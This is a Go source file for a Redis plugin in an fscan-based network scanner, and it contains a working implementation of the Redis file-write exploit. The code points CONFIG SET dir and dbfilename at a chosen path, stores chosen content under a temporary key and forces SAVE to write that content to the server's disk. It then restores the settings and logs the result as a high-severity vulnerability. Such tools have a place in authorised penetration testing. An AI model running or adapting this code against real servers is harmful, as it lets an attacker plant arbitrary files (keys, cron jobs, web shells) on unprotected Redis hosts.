//go:build plugin_redis || !plugin_selective

package services

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"path"
	"strconv"
	"strings"
	"time"

	"github.com/google/uuid"
	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/output"
)

// Unlike the upstream text-only path, persist both operation and recovery
// evidence. Use a unique temporary key and preserve the exact original config.
func (p *RedisPlugin) skyshieldWriteFile(ctx context.Context, info *common.HostInfo, conn net.Conn, config *common.Config, session *common.ScanSession) {
	reader := bufio.NewReaderSize(conn, 65536)
	details := map[string]interface{}{"service": "redis", "operation": "redis_file_write", "write_path": config.Redis.WritePath, "file_format": "redis_rdb", "success": false, "config_restored": true, "temporary_key_removed": true}
	key := "skyshield:verify:" + uuid.NewString()
	var originalDir, originalName string
	configTouched, keyTouched := false, false
	command := func(args ...string) (interface{}, error) {
		if e := conn.SetDeadline(time.Now().Add(config.ModuleTimeout())); e != nil { return nil, e }
		if _, e := conn.Write(buildRedisCommand(args...)); e != nil { return nil, e }
		return skyshieldRedisReply(reader, 0)
	}
	okCommand := func(args ...string) error {
		v, e := command(args...)
		if e != nil { return e }
		text, ok := v.(string)
		if !ok || text != "OK" { return fmt.Errorf("unexpected Redis acknowledgement") }
		return nil
	}
	defer func() {
		// Recovery is attempted even if the operation's context has expired.
		if configTouched {
			e1 := okCommand("CONFIG", "SET", "dbfilename", originalName)
			e2 := okCommand("CONFIG", "SET", "dir", originalDir)
			details["config_restored"] = e1 == nil && e2 == nil
			if e1 != nil || e2 != nil { details["restore_error"] = fmt.Sprintf("dbfilename: %v; dir: %v", e1, e2) }
		}
		if keyTouched {
			_, e := command("DEL", key)
			details["temporary_key_removed"] = e == nil
			if e != nil { details["cleanup_error"] = e.Error() }
		}
		kind, status := output.TypeService, "redis_file_write_failed"
		if details["success"] == true {
			kind, status = output.TypeVuln, "redis_file_write_confirmed"
			details["vulnerability"] = "Redis 文件写入"
			details["severity"] = "high"
			details["artifact_retained"] = true
		}
		_ = session.SaveResult(&output.ScanResult{Time: time.Now(), Type: kind, Target: info.Target(), Status: status, Details: details})
	}()
	fail := func(e error) { details["error"] = e.Error() }
	getConfig := func(name string) (string, error) {
		v, e := command("CONFIG", "GET", name)
		if e != nil { return "", e }
		values, ok := v.([]interface{})
		if !ok || len(values) != 2 { return "", fmt.Errorf("invalid Redis CONFIG GET response") }
		configName, ok := values[0].(string)
		if !ok || configName != name { return "", fmt.Errorf("invalid Redis configuration key") }
		text, ok := values[1].(string)
		if !ok || text == "" { return "", fmt.Errorf("empty Redis configuration") }
		return text, nil
	}
	var e error
	if originalDir, e = getConfig("dir"); e != nil { fail(e); return }
	if originalName, e = getConfig("dbfilename"); e != nil { fail(e); return }
	if e = ctx.Err(); e != nil { fail(e); return }
	configTouched = true // A failed acknowledgement may still have changed it.
	if e = okCommand("CONFIG", "SET", "dir", path.Dir(config.Redis.WritePath)); e != nil { fail(e); return }
	if e = okCommand("CONFIG", "SET", "dbfilename", path.Base(config.Redis.WritePath)); e != nil { fail(e); return }
	keyTouched = true
	if e = okCommand("SET", key, config.Redis.WriteContent); e != nil { fail(e); return }
	if e = ctx.Err(); e != nil { fail(e); return }
	if e = okCommand("SAVE"); e != nil { fail(e); return }
	details["success"] = true
}

// Bounded RESP2 decoding, without waiting for a connection timeout per reply.
func skyshieldRedisReply(r *bufio.Reader, depth int) (interface{}, error) {
	if depth > 4 { return nil, fmt.Errorf("Redis reply nesting limit") }
	line, e := r.ReadSlice('\n')
	if e != nil { return nil, e }
	if len(line) < 3 || line[len(line)-2] != '\r' { return nil, fmt.Errorf("invalid Redis reply") }
	kind, text := line[0], string(line[1:len(line)-2])
	switch kind {
	case '+': return text, nil
	case '-': return nil, fmt.Errorf("Redis: %s", text)
	case ':': return strconv.ParseInt(text, 10, 64)
	case '$':
		n, e := strconv.Atoi(text)
		if e != nil || n < 0 || n > 1<<20 { return nil, fmt.Errorf("invalid Redis bulk reply length") }
		data := make([]byte, n+2)
		if _, e = io.ReadFull(r, data); e != nil { return nil, e }
		if !strings.HasSuffix(string(data), "\r\n") { return nil, fmt.Errorf("invalid Redis bulk terminator") }
		return string(data[:n]), nil
	case '*':
		n, e := strconv.Atoi(text)
		if e != nil || n < 0 || n > 32 { return nil, fmt.Errorf("invalid Redis array length") }
		values := make([]interface{}, n)
		for i := range values { values[i], e = skyshieldRedisReply(r, depth+1); if e != nil { return nil, e } }
		return values, nil
	default: return nil, fmt.Errorf("unsupported Redis reply type")
	}
}
